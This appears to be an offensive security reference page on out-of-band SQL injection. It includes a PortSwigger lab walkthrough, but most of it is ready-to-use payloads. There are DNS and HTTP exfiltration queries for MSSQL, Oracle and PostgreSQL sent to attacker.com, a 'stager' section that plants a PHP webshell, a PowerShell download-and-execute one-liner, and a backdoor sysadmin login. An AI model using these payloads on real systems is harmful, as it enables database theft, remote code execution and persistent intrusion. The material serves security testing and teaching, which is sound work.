<p>
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CRITICAL</span>&nbsp;
<span style="background:#f57c00;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CWE-89</span>&nbsp;
<span style="background:#7b1fa2;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CAPEC-7</span>&nbsp;
<span style="background:#d32f2f;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">CVSS 9.8</span>&nbsp;
<span style="background:#1565c0;color:#fff;padding:2px 8px;border-radius:3px;font-weight:bold;">OWASP A05:2025</span>
</p>

# Out-of-Band (OOB) SQL Injection

**CAT-01 > SQL Injection > Out-of-Band**

---

## Table of Contents

1. [Overview](#overview)
2. [Understanding From Zero](#understanding-from-zero)
3. [Attack Surface Identification](#attack-surface-identification)
4. [How It Works](#how-it-works)
5. [Detection and Validation](#detection-and-validation)
6. [Beginner Lab Walkthrough](#beginner-lab-walkthrough)
7. [Techniques](#techniques)
8. [Tactics (MITRE ATT&CK Mapping)](#tactics-mitre-attck-mapping)
9. [Tools](#tools)
10. [Payload Crafting](#payload-crafting)
11. [Exploitation (10 Steps: OOB Confirmation to Full Data Dump)](#exploitation-10-steps-oob-confirmation-to-full-data-dump)
12. [Post-Exploitation](#post-exploitation)
13. [Detection Evasion](#detection-evasion)
14. [Variations and Edge Cases](#variations-and-edge-cases)
15. [Modern Stack Specifics](#modern-stack-specifics)
16. [Real-World Examples](#real-world-examples)
17. [Skill Progression Path](#skill-progression-path)
18. [Defensive Countermeasures](#defensive-countermeasures)
19. [References](#references)
20. [AI Agent Metadata](#ai-agent-metadata)

---

## Overview

Out-of-band SQL injection forces the database server to initiate an outbound network request -- DNS lookup, HTTP call, SMB connection, LDAP query, or SMTP handshake -- that carries extracted data to an attacker-controlled server over a channel entirely separate from the HTTP response. The attacker never reads the exfiltrated data from the application's HTTP body, error messages, boolean content differences, or response timing. Instead, the data arrives at a DNS listener as a subdomain label, at an HTTP server as a URL path parameter, or at an SMB listener as a UNC path component. The HTTP response the attacker receives from the web application is irrelevant. The data already left through the back door.

The mechanism depends on a fundamental architectural reality: databases are not isolated processes. They run on operating systems with network stacks, DNS resolvers, and outbound connectivity. Microsoft SQL Server ships with `xp_dirtree`, `xp_fileexist`, and `xp_subdirs` -- extended stored procedures that resolve UNC paths, triggering DNS lookups even before checking file permissions. Oracle Database ships with `UTL_HTTP`, `UTL_INADDR`, `DBMS_LDAP`, `HTTPURITYPE`, `UTL_TCP`, and `UTL_SMTP` -- a full suite of network client functions accessible from SQL context. PostgreSQL provides `COPY TO PROGRAM`, which executes arbitrary OS commands directly from a query. Even Oracle's XML parser can be weaponized: injecting an XMLType with an external DTD entity causes the parser to fetch a remote URL, leaking concatenated query results as subdomain components in the DNS lookup that precedes the HTTP connection. Every one of these functions turns the database into an HTTP client, DNS resolver, or SMB initiator -- sending data outward through a network path the application layer never monitors.

DNS is the protocol of choice for OOB exfiltration because it is almost never firewalled outbound. Port 53 UDP traffic is required for basic hostname resolution, and blocking it breaks virtually every service on the network. Even in environments with strict egress rules that block HTTP (80/443) and SMB (445), DNS resolution almost always passes through. The attacker registers a domain, points its NS records to a server they control, and captures every DNS query that arrives. When the database resolves `admin-password-hash.attacker.com`, that query traverses the corporate DNS resolver, exits the network, and reaches the attacker's nameserver -- carrying the extracted password in the subdomain label. The query itself is the data channel. No HTTP response is needed. No connection to the attacker's IP is visible to the application. The exfiltration happens at a layer below what WAFs, reverse proxies, and application-level logging are designed to monitor.

OOB techniques are classified as the highest-capability tier in the SQL injection hierarchy because they bypass every defensive signal that other blind techniques depend on. Boolean-based blind requires observable content differences between TRUE and FALSE responses. Time-based blind requires measurable response latency differences. Both fail against asynchronous execution architectures (queued jobs, message buses, fire-and-forget SQL), where the injected query executes after the HTTP response has already been sent. OOB injection works regardless of execution timing because the outbound request from the database is independent of the web application's response lifecycle. PortSwigger's research team explicitly notes that OAST (Out-of-Band Application Security Testing) techniques are "often preferable even in situations where other techniques for blind exploitation do work" because they have a "high chance of success" and enable "direct data exfiltration" without inference.

The real-world impact is severe and well-documented. CVE-2023-48788 (FortiClient EMS, CVSS 9.8) was exploited using MSSQL stacked queries to re-enable `xp_cmdshell` and establish OOB command execution -- CISA KEV listed with confirmed active exploitation. CVE-2024-43468 (Microsoft SCCM, CVSS 9.8) executes SQL as a sysadmin-level machine account, giving trivial access to all MSSQL OOB functions. CVE-2024-9264 (Grafana, CVSS 9.4) introduced an entirely new OOB vector through DuckDB's embedded SQL engine, where `read_csv_auto()` and the `httpfs` extension enable HTTP-based exfiltration from within an analytics query. The Cl0p ransomware group weaponized SQLi-to-OOB chains in two of the largest breaches in history: MOVEit Transfer (CVE-2023-34362, 8,000+ organizations) and Accellion FTA (CVE-2021-27101, 100+ organizations). In both cases, SQL injection provided initial access, and a deployed webshell served as the persistent OOB exfiltration channel -- separating the injection vector from the data theft path to evade detection.

This page completes the SQL injection series. Classic, error-based, union-based, boolean blind, and time-based blind are covered on pages 01-05. OOB is the technique that works when nothing else does.

---

## Understanding From Zero

### The Core Concept (No Jargon)

Imagine you are a student in a classroom taking an exam. The teacher is watching everything that comes out of your mouth -- you cannot speak answers aloud (that would be classic SQLi returning data in the response). You cannot cough in a pattern to signal letters (that would be boolean blind, changing observable behavior). You cannot take suspiciously long pauses before writing (that would be time-based blind, measurable delays).

But the teacher is not watching what happens under the desk. You tear off a corner of paper, write the answer on it, and slip it to the student sitting behind you. That student passes it backward until it reaches your friend at the back of the room. The teacher sees nothing unusual. Your mouth stayed shut. Your timing was normal. Your paper looks the same as everyone else's. But the answer left the room through a channel the teacher was not monitoring.

That is out-of-band SQL injection. The database (you) has the secret data (the answer). The application (the teacher) monitors the HTTP response (what comes out of your mouth). But the database sends the data through a DNS request (the note under the desk) to the attacker's server (your friend at the back). The application never sees it leave.

DNS is the preferred note-passing channel because it works like the school's ventilation system -- it is always running, everyone depends on it, and nobody checks what is riding on it. Blocking DNS would be like sealing the air vents -- everything in the building stops working. So the notes pass through freely, carrying database passwords encoded as subdomain labels that look like ordinary DNS queries to anyone who glances at the network traffic.

### What's Actually Happening (Technical)

The application has vulnerable code like this:

```python
tracking_id = request.cookies.get('TrackingId')
query = f"SELECT * FROM tracking WHERE id = '{tracking_id}'"
db.execute(query)
# No output, no errors, no timing -- response is always 200 OK
```

The attacker injects a payload that makes the database resolve an attacker-controlled domain:

```
TrackingId=x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [ <!ENTITY % r SYSTEM "http://'||(SELECT password FROM users
WHERE username='administrator')||'.attacker.com/"> %r;]>'),'/l') FROM dual--
```

The Oracle database parses the XML, encounters the external DTD entity, and attempts to fetch `http://S3cretP4ss.attacker.com/`. This triggers a DNS lookup for `S3cretP4ss.attacker.com` at the attacker's nameserver. The attacker reads `S3cretP4ss` from the DNS query log. The HTTP response to the original web request is unchanged -- still 200 OK with the same body. The password exited through DNS.

---

## Attack Surface Identification

### Database OOB Capability Matrix

| Database | OOB Capability | Primary Protocol | Minimum Privilege | OS Dependency |
|----------|---------------|-----------------|-------------------|---------------|
| **MSSQL** | Richest -- 11+ functions | DNS/SMB (UNC paths) | PUBLIC (xp_dirtree) | Windows for UNC; any for xp_cmdshell |
| **Oracle** | Most diverse -- 10+ packages | HTTP/DNS/LDAP/TCP/SMTP | None on unpatched (XMLType XXE) | Cross-platform |
| **PostgreSQL** | Moderate -- requires superuser | DNS/HTTP (via OS commands) | Superuser or pg_execute_server_program | Cross-platform |
| **MySQL** | Severely limited | SMB/DNS (UNC paths) | FILE privilege | **Windows ONLY** |
| **SQLite** | Effectively none | SMB (UNC via load_extension) | Extension loading enabled | **Windows ONLY** |
| **DuckDB** | Novel -- HTTP native | HTTP/S3 (built-in) | Query execution | Cross-platform (in-process) |

### Per-Database OOB Function Reference

#### MSSQL Functions

| Function | Protocol | Privilege Required | Data Exfil | Notes |
|----------|----------|-------------------|------------|-------|
| `xp_dirtree` | SMB/DNS | PUBLIC (default) | Yes | DNS lookup occurs before permission check |
| `xp_fileexist` | SMB/DNS | PUBLIC (default) | Yes | Same UNC mechanism as xp_dirtree |
| `xp_subdirs` | SMB/DNS | PUBLIC (default) | Yes | Rarely in WAF rulesets |
| `fn_xe_file_target_read_file` | SMB/DNS | VIEW SERVER STATE | Yes | Extended Events file reader |
| `fn_get_audit_file` | SMB/DNS | CONTROL SERVER | Yes | SQL Audit file reader |
| `fn_trace_gettable` | SMB/DNS | ALTER TRACE | Yes | SQL Trace file reader |
| `xp_cmdshell` | Any (OS cmd) | sysadmin | Yes | Disabled by default since MSSQL 2005 |
| `OPENROWSET` | TCP/DNS | Ad Hoc Queries enabled | Yes | OLE DB remote data access |
| `sp_OACreate/sp_OAMethod` | HTTP/HTTPS | sysadmin + OLE enabled | Yes | Full HTTP client via MSXML2 or WinHTTP |
| `CLR Assembly` | HTTP/DNS | sysadmin | Yes | Custom .NET code in SQL context |
| `sp_add_jobstep` | Any (OS cmd) | SQLAgentOperator+ | Yes | SQL Server Agent job execution |

#### Oracle Functions

| Function | Protocol | Privilege Required | Patched? | Notes |
|----------|----------|-------------------|----------|-------|
| `XMLType` + external DTD | HTTP/DNS | None (unpatched) | Patched in newer versions | XXE in XML parser -- bypasses ACLs |
| `UTL_INADDR.GET_HOST_ADDRESS` | DNS | Network ACL | Works on patched | DNS resolution only |
| `UTL_HTTP.REQUEST` | HTTP | Network ACL | Works on patched | Full HTTP GET/POST |
| `HTTPURITYPE.GETCLOB()` | HTTP | Network ACL | Works on patched | HTTP via abstract URI type |
| `DBMS_LDAP.INIT` | LDAP/DNS | PUBLIC (often) | Works on patched | DNS via LDAP connection init |
| `SYS.DBMS_LDAP.INIT` | LDAP/DNS | PUBLIC (often) | Works on patched | SYS schema variant |
| `UTL_TCP` | TCP (raw) | Network ACL | Works on patched | Arbitrary TCP connections |
| `UTL_SMTP.OPEN_CONNECTION` | SMTP/DNS | Network ACL | Works on patched | SMTP protocol client |
| `DBMS_CLOUD.SEND_REQUEST` | HTTP/HTTPS | CREATE CREDENTIAL | 19c+ only | Modern HTTP client |
| `SYS_DNSRESOLVE` | DNS | DBA/elevated | 18c+ only | Direct DNS resolution |

#### PostgreSQL Functions

| Function | Privilege | Protocol | Notes |
|----------|-----------|----------|-------|
| `COPY TO PROGRAM` | Superuser / pg_execute_server_program | Any (OS cmd) | Most powerful -- full shell access |
| `dblink_connect` | dblink extension + DBA | TCP/DNS | DNS via connection attempt |
| PL/pgSQL + COPY UNC | Superuser | SMB/DNS | Windows only |
| `system()` C function | Superuser + CREATE | Any (OS cmd) | Wrapper around libc system() |
| `lo_export` | Superuser | Filesystem/SMB | Large object write to UNC (Windows) |

#### MySQL Functions

| Function | Platform | Privilege | Protocol | Notes |
|----------|----------|-----------|----------|-------|
| `LOAD_FILE` (UNC) | **Windows ONLY** | FILE | SMB/DNS | Linux = no OOB |
| `INTO OUTFILE` (UNC) | **Windows ONLY** | FILE | SMB/DNS | Writes trigger SMB |
| `LOAD DATA INFILE` (UNC) | **Windows ONLY** | FILE | SMB/DNS | Read from UNC share |
| UDF (sys_exec/sys_eval) | Any OS | Plugin dir write | Any | Custom shared library |

### Critical Insight: MySQL on Linux Has No Native OOB

PentestMonkey explicitly marks DNS exfiltration from MySQL on Linux as "Impossible?" through standard SQL functions. All MySQL OOB techniques depend on UNC path resolution, which is a Windows-only mechanism. On Linux, the only path to OOB is deploying a User Defined Function (UDF) -- a compiled shared library placed in the MySQL plugin directory -- which requires write access to that directory and the CREATE FUNCTION privilege.

---

## How It Works

```mermaid
sequenceDiagram
    participant A as Attacker
    participant W as Web Application
    participant D as Database Server
    participant N as Attacker DNS/HTTP Server

    A->>W: HTTP Request with OOB SQLi payload
    W->>D: Execute SQL query containing OOB function
    Note over W: Returns normal HTTP response (200 OK)
    W-->>A: HTTP Response (no data, no error, no delay)

    Note over D: Database processes injected SQL
    D->>D: Executes OOB function (xp_dirtree, UTL_HTTP, etc.)
    D->>N: Outbound request (DNS/HTTP/SMB) with data in hostname/URL
    Note over N: Attacker reads exfiltrated data from request logs

    Note over A,N: Data exfiltrated via SEPARATE CHANNEL
    Note over A,N: HTTP response was irrelevant -- data arrived via DNS
```

### Step-by-Step DNS Exfiltration Flow

1. **Attacker sets up listener**: Registers domain (e.g., `oob.attacker.com`), configures NS records pointing to their server, runs DNS listener on port 53
2. **Attacker injects payload**: Sends HTTP request with SQL injection that concatenates a query result into a hostname
3. **Web application executes query**: Passes the injected SQL to the database
4. **Database evaluates OOB function**: `xp_dirtree('\\' + (SELECT password FROM users) + '.oob.attacker.com\x')` or `UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual)||'.oob.attacker.com')`
5. **OS DNS resolver activates**: The database host resolves `password-value.oob.attacker.com`
6. **DNS query traverses network**: Recursive resolver forwards the query to `oob.attacker.com`'s authoritative nameserver (attacker's server)
7. **Attacker captures data**: Reads `password-value` from the subdomain label in the DNS query log
8. **Application returns normally**: HTTP 200 OK with unchanged response body -- no trace of exfiltration in the HTTP layer

---

## Detection and Validation

### Phase 1: Confirm OOB Connectivity

Before extracting data, confirm the database can make outbound requests:

**MSSQL** -- inject the simplest UNC path:
```sql
'; EXEC master..xp_dirtree '\\COLLABORATOR-SUBDOMAIN\a'--
```

**Oracle** -- inject XMLType with external entity:
```sql
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % r SYSTEM "http://COLLABORATOR-SUBDOMAIN/"> %r;]>'),'/l') FROM dual--
```

**PostgreSQL** -- inject COPY TO PROGRAM:
```sql
'; COPY (SELECT '') TO PROGRAM 'nslookup COLLABORATOR-SUBDOMAIN'--
```

**MySQL (Windows only)** -- inject LOAD_FILE:
```sql
' UNION SELECT LOAD_FILE('\\\\COLLABORATOR-SUBDOMAIN\\a')--
```

If a DNS/HTTP interaction appears in Burp Collaborator or interactsh, OOB connectivity is confirmed. If not, try alternative functions for the same database (see fallback chains in Detection Evasion section).

### Phase 2: Extract Data

Replace the detection payload with one that concatenates query output into the subdomain:

```sql
-- MSSQL: extract current user
'; DECLARE @d VARCHAR(1024);SELECT @d=SYSTEM_USER;EXEC('master..xp_dirtree "\\'+@d+'.COLLABORATOR\a"')--

-- Oracle: extract administrator password
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % r SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.COLLABORATOR/"> %r;]>'),'/l') FROM dual--
```

### Phase 3: Verify Exfiltrated Data

The extracted value appears as a subdomain label in the DNS interaction log. For Burp Collaborator: check the Collaborator tab, click on the DNS interaction, and read the subdomain. For interactsh: the CLI prints the full domain including the data-bearing subdomain.

---

## Beginner Lab Walkthrough

### PortSwigger Lab: "Blind SQL injection with out-of-band data exfiltration"

**Lab URL**: https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration

**Objective**: Extract the administrator's password via DNS exfiltration and log in.

**Database**: Oracle (query executes asynchronously -- no boolean/time signals work)

**Injection Point**: `TrackingId` cookie

**Target Table**: `users` (columns: `username`, `password`)

#### Step 1: Open Burp Collaborator Client

In Burp Suite Professional, go to the Collaborator tab. Click "Copy to clipboard" to generate a unique Collaborator subdomain (e.g., `a1b2c3d4e5.burpcollaborator.net`).

#### Step 2: Craft the OOB Exfiltration Payload

The payload uses Oracle's XMLType XXE to force an HTTP request containing the password as a subdomain:

```
TrackingId=x' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.a1b2c3d4e5.burpcollaborator.net/"> %remote;]>'),'/l') FROM dual--
```

#### Step 3: URL-Encode and Send

URL-encode the payload for use in the cookie header:

```
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.a1b2c3d4e5.burpcollaborator.net/">+%25remote%3b]>'),'/l')+FROM+dual--
```

Send the request using Burp Repeater.

#### Step 4: Poll Collaborator for Results

Return to the Collaborator tab. Click "Poll now." A DNS interaction appears showing the full domain queried by the Oracle server:

```
S3cureP4ssw0rd.a1b2c3d4e5.burpcollaborator.net
```

The administrator's password is `S3cureP4ssw0rd` (the subdomain before your Collaborator domain).

#### Step 5: Log In

Navigate to the login page, enter `administrator` / `S3cureP4ssw0rd`, and the lab is solved.

#### Why This Works

The Oracle XMLType parser encounters the external DTD entity and attempts to resolve `http://S3cureP4ssw0rd.a1b2c3d4e5.burpcollaborator.net/`. This triggers a DNS lookup for that hostname. The DNS query reaches Burp's Collaborator server, which logs the full domain including the data-bearing subdomain. The application's HTTP response is unchanged -- no error, no data, no timing difference. The password exited entirely through DNS.

---

## Techniques

### Level 0: Understanding DNS as a Data Channel

DNS is the backbone of the internet's naming system. Every time any program needs to contact a hostname, the operating system performs a DNS lookup to translate that name into an IP address. This lookup is a UDP packet sent to port 53 of a DNS resolver, which recursively queries authoritative nameservers until it gets an answer.

The critical insight for OOB exfiltration: the subdomain labels in a DNS query are arbitrary strings chosen by whoever initiated the lookup. If the database resolves `extracted-data.attacker.com`, the string `extracted-data` is visible to the authoritative nameserver for `attacker.com` -- which the attacker controls.

**DNS label constraints** (RFC 1035):

| Constraint | Limit |
|-----------|-------|
| Max characters per label | 63 |
| Max total FQDN length | 253 |
| Max subdomain levels | 127 |
| Allowed characters | a-z, 0-9, hyphen (-) |
| Cannot start/end with | Hyphen |
| Case sensitivity | Case-insensitive |

**Practical capacity**: Hex encoding doubles data size (1 byte becomes 2 hex chars), so a 63-char label carries approximately 31 bytes of original data. Using multiple subdomain levels (`chunk1.chunk2.chunk3.attacker.com`), a single DNS query can carry roughly 200 characters of hex-encoded data.

**DNS caching**: DNS responses are cached by resolvers. Each exfiltration query MUST use a unique value or include a random nonce prefix to bypass caching. Otherwise, the resolver returns a cached answer and the query never reaches the attacker's nameserver.

### Level 1: Basic OOB Callbacks

#### MSSQL -- xp_dirtree DNS Callback

The simplest OOB technique. `xp_dirtree` is an extended stored procedure that lists directory contents. When given a UNC path (`\\hostname\share`), it triggers a DNS lookup followed by an SMB connection. The DNS lookup happens even if the user lacks permission to list the directory.

```sql
-- Detection only (no data)
EXEC master..xp_dirtree '\\attacker.com\test'

-- Data exfiltration: current user
DECLARE @d VARCHAR(1024);
SELECT @d = SYSTEM_USER;
EXEC('master..xp_dirtree "\\'+@d+'.attacker.com\x"')
```

**Privilege**: PUBLIC role (default EXECUTE granted). No special configuration needed.

#### Oracle -- UTL_INADDR DNS Callback

`UTL_INADDR.GET_HOST_ADDRESS` resolves a hostname to an IP address. The hostname argument triggers a DNS lookup at the OS level.

```sql
-- Detection only
SELECT UTL_INADDR.GET_HOST_ADDRESS('attacker.com') FROM dual

-- Data exfiltration: current user
SELECT UTL_INADDR.GET_HOST_ADDRESS(
  (SELECT user FROM dual) || '.attacker.com'
) FROM dual
```

**Privilege**: Requires EXECUTE on UTL_INADDR and network ACL grants on Oracle 12c+.

### Level 2: Data Extraction via DNS Subdomains

#### SUBSTRING Chunking for Large Data

When the target data exceeds 63 characters (DNS label limit), extract it in chunks with sequence numbers:

**MSSQL chunked exfiltration**:
```sql
DECLARE @data VARCHAR(4000), @c INT;
SELECT @data = (SELECT TOP 1 long_column FROM sensitive_table);
SET @c = 1;
WHILE @c <= LEN(@data)
BEGIN
  EXEC('master..xp_dirtree "\\' + CAST((@c/30) AS VARCHAR) + '.'
    + CONVERT(VARCHAR(60), CAST(SUBSTRING(@data, @c, 30) AS VARBINARY(30)), 2)
    + '.oob.attacker.com\x"');
  SET @c = @c + 30;
END
```

DNS queries arrive as:
```
0.656d61696c5f61646472657373.oob.attacker.com    (chunk 0)
1.5f686f6d655f70686f6e65.oob.attacker.com        (chunk 1)
```

**Oracle chunked exfiltration**:
```sql
-- First 40 characters
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE r [ <!ENTITY % x SYSTEM "http://'
  || SUBSTR((SELECT password FROM users WHERE ROWNUM=1), 1, 40)
  || '.attacker.com/"> %x;]>'),'/l') FROM dual

-- Next 40 characters (offset 41)
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE r [ <!ENTITY % x SYSTEM "http://'
  || SUBSTR((SELECT password FROM users WHERE ROWNUM=1), 41, 40)
  || '.attacker.com/"> %x;]>'),'/l') FROM dual
```

#### DNS-Safe Encoding

Data containing characters invalid in DNS labels (spaces, dots, special characters, uppercase) must be encoded before exfiltration:

**Hex encoding** (safest -- works everywhere):
```sql
-- MSSQL
DECLARE @d VARCHAR(1024);
SELECT @d = CONVERT(VARCHAR(1024), CAST((SELECT TOP 1 password FROM users) AS VARBINARY(256)), 2);
EXEC('master..xp_dirtree "\\'+@d+'.attacker.com\x"')

-- Oracle
SELECT RAWTOHEX(UTL_RAW.CAST_TO_RAW(
  (SELECT password FROM users WHERE ROWNUM=1)
)) FROM dual

-- MySQL
SELECT HEX((SELECT password FROM users LIMIT 1))
```

**Reassembly on attacker side** (Python):
```python
import binascii
data_hex = "53336372657450347373"  # from DNS query
print(binascii.unhexlify(data_hex).decode())  # -> S3cretP4ss
```

### Level 3: Oracle XMLType XXE, OLE Automation HTTP, COPY TO PROGRAM

#### Oracle XMLType XXE -- Bypasses Network ACLs

This is the most reliable Oracle OOB vector because it operates through the XML parser's external entity resolution -- a different code path from the UTL_* network packages. On unpatched installations, it works without any network ACL grants.

```sql
SELECT EXTRACTVALUE(
  xmltype('<?xml version="1.0" encoding="UTF-8"?>
    <!DOCTYPE root [
      <!ENTITY % remote SYSTEM "http://'
      ||(SELECT password FROM users WHERE username='administrator')
      ||'.attacker.com/">
      %remote;
    ]>'),
  '/l'
) FROM dual
```

**How the chain works**: SQL injection inserts a UNION SELECT. The `xmltype()` function parses the injected XML. The XML contains an external DTD entity (`SYSTEM "http://..."`). Oracle's XML parser fetches the external resource, triggering a DNS lookup for the hostname. The hostname contains the concatenated query result. The attacker reads it from DNS.

**Why this bypasses ACLs**: Standard Oracle OOB functions (UTL_HTTP, UTL_INADDR, DBMS_LDAP) require explicit network ACL grants since Oracle 12c. The XMLType XXE technique works through the XML parsing layer, which historically did not check ACLs. Oracle has patched this, but many installations remain unpatched.

**Multi-protocol XXE**: The external entity URL can use different protocol handlers:
- `http://data.attacker.com/` -- HTTP callback + DNS
- `ftp://attacker.com/data` -- FTP callback
- `gopher://attacker.com/data` -- Gopher callback
- `\\attacker.com\share` -- SMB/UNC callback (Windows)

#### MSSQL OLE Automation -- Full HTTP Client

When `xp_cmdshell` is disabled but OLE Automation Procedures are enabled, MSSQL becomes a full HTTP client:

```sql
-- Enable OLE Automation (if sysadmin)
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;

-- HTTP GET with exfiltrated data
DECLARE @token INT;
DECLARE @data NVARCHAR(4000);
DECLARE @url NVARCHAR(4000);
SELECT @data = (SELECT TOP 1 password FROM users);
SET @url = 'http://attacker.com/?d=' + @data;
EXEC sp_OACreate 'MSXML2.ServerXMLHTTP', @token OUT;
EXEC sp_OAMethod @token, 'open', NULL, 'GET', @url, 'false';
EXEC sp_OAMethod @token, 'send';
EXEC sp_OADestroy @token;
```

Alternative COM objects: `WinHttp.WinHttpRequest.5.1` can be used instead of `MSXML2.ServerXMLHTTP` if the latter is blocked.

#### PostgreSQL COPY TO PROGRAM -- OS Command Execution

The most powerful PostgreSQL OOB technique. Executes arbitrary OS commands from SQL context:

```sql
-- DNS exfiltration via nslookup
COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT current_user)||'.attacker.com'

-- HTTP exfiltration via curl
COPY (SELECT '') TO PROGRAM 'curl http://attacker.com/?d='||(SELECT current_user)

-- Reusable PL/pgSQL function for repeated exfiltration
CREATE OR REPLACE FUNCTION exfil(query TEXT) RETURNS VOID AS $$
DECLARE result TEXT; cmd TEXT;
BEGIN
  EXECUTE query INTO result;
  cmd := E'COPY (SELECT \'\') TO PROGRAM \'nslookup '||result||E'.attacker.com\'';
  EXECUTE cmd;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;

SELECT exfil('SELECT current_user');
SELECT exfil('SELECT passwd FROM pg_shadow LIMIT 1');
```

**Privilege**: Requires superuser or membership in `pg_execute_server_program` role (PostgreSQL 11+).

### Level 4: The Stager Technique, DuckDB Embedded OLAP OOB, Custom Listeners, DNS Binary Search

### The Stager Technique

The Stager is the most operationally significant OOB methodology. It uses OOB as a **bootstrap channel** -- not the primary exfiltration path, but a confirmation and staging mechanism that pivots to a faster, more capable channel.

**The core problem**: DNS exfiltration is slow. The 63-character label limit, hex encoding overhead, and one-query-per-value constraint make bulk data extraction impractical. Dumping a 10,000-row table through DNS subdomains could take hours and generates thousands of anomalous DNS queries. The Stager solves this by using OOB only for initial confirmation and minimal enumeration, then deploying a persistent high-bandwidth exfiltration channel.

#### Phase 1: CONFIRM (Single OOB Ping)

```sql
-- Single DNS query confirms injection exists
'; EXEC xp_dirtree '\\canary.attacker.com\x'--
```

Result: DNS hit at attacker's nameserver. Injection confirmed. Zero data extracted.

#### Phase 2: ENUMERATE (OOB Data Per Query)

```sql
-- Extract first table name
'; DECLARE @d VARCHAR(99)=(SELECT TOP 1 name FROM sysobjects WHERE xtype='U');
  EXEC xp_dirtree '\\'+@d+'.attacker.com\x'--
```

Result: Table name arrives as DNS subdomain. Repeat for column names. Minimal queries (5-10 total).

#### Phase 3: STAGE (Deploy Persistent Exfiltration Channel)

**Option A -- Write a webshell** (when the web root is writable):
```sql
'; SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/.s.php'--
```
Now the attacker has direct command execution without further SQLi.

**Option B -- Enable xp_cmdshell and download stager** (MSSQL):
```sql
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
  EXEC xp_cmdshell 'powershell IEX(New-Object Net.WebClient).DownloadString(''http://attacker.com/stage2.ps1'')'--
```
Staged PowerShell script runs with the database service account's privileges.

**Option C -- Create a new database user with remote access**:
```sql
'; CREATE LOGIN stager WITH PASSWORD='P@ssw0rd123';
  EXEC sp_addsrvrolemember 'stager','sysadmin';--
```
Now connect directly to the database from outside. Full access. No more SQLi needed.

#### Phase 4: EXFILTRATE (Via Staged Channel)

Use the webshell, command shell, or direct database connection to dump everything at high speed. OOB was the initial foothold -- the staged channel handles the heavy lifting.

#### When to Use Stager vs. Pure OOB

| Scenario | Approach |
|----------|----------|
| Need 1-2 values (version, current_user) | Pure OOB -- one query per value |
| Need to dump a full table | Stager -- stage a faster channel |
| Target has egress filtering (no HTTP out) | DNS-only OOB for everything (slow but works) |
| Need persistent access for future testing | Stager -- create user or webshell |
| All OOB functions blocked by WAF | Chain: blind boolean to find writable path, then stage |

---

### DuckDB: The Embedded OLAP Paradigm Shift in OOB SQL Injection

> **Novel coverage.** This subsection documents a fundamental change in how OOB SQL injection works that existing resources treat as a footnote. DuckDB is not "another database with OOB functions." It is an embedded analytical engine where HTTP data access is the **primary design purpose**, not an abusable side effect. The security model that governs traditional database OOB -- network ACLs, database firewalls, privileged function revocation -- does not exist here. Everything you know about defending against OOB SQL injection assumes a client-server database. DuckDB breaks that assumption.

#### The Architectural Divide: Client-Server vs Embedded OLAP

Every traditional database OOB technique documented on this page operates within the same architectural model: a **client-server database** running as a separate process on a dedicated port, managed by a DBA, protected by network-level controls. The application connects to the database over TCP. The DBA configures who can access which functions. The network team controls which ports are open outbound. The security team monitors the database server's DNS traffic.

DuckDB operates in a fundamentally different model. It is an **embedded, in-process analytical database** -- a C++ library linked directly into the host application binary. When Grafana, dbt, Jupyter, or Metabase uses DuckDB, there is no separate database process. There is no TCP connection between "application" and "database." DuckDB executes inside the application's memory space, sharing the application's process ID, network namespace, file descriptors, environment variables, and cloud credentials. The database IS the application.

This architectural difference has five security consequences that invalidate traditional OOB defenses:

1. **No database port to firewall.** Traditional defense: block outbound connections from the database server IP. With DuckDB, the "database server" is the application server. Blocking outbound connections from the Grafana server blocks Grafana itself.

2. **No database process to monitor.** Traditional defense: alert when the database process (`sqlservr.exe`, `oracle`, `postgres`) makes DNS queries. With DuckDB, all network activity comes from the host process (`grafana-server`, `python3`, `node`). There is no distinct database process to fingerprint.

3. **No DBA to configure access controls.** Traditional defense: revoke EXECUTE on `xp_dirtree`, configure Oracle network ACLs, restrict `pg_execute_server_program`. With DuckDB, there is no DBA. The developer embedding DuckDB must explicitly set security configurations in code -- and most do not.

4. **No privilege boundary between application and database.** Traditional defense: the database connection uses a low-privilege account without `sysadmin` or `FILE` rights. With DuckDB, the database executes with the full privileges of the host process. If the application runs as root, DuckDB runs as root. If the application has an IAM role with S3 access, DuckDB inherits that role.

5. **HTTP data access is the primary feature, not an exploitable side effect.** When MSSQL's `xp_dirtree` triggers a DNS lookup, that is a side effect of directory listing. When Oracle's `UTL_HTTP` makes an HTTP request, that is an integration utility. When DuckDB's `read_csv_auto('https://...')` fetches a remote file, **that is the database doing exactly what it was designed to do.** The OOB vector is not a bug in DuckDB. It is DuckDB working as intended.

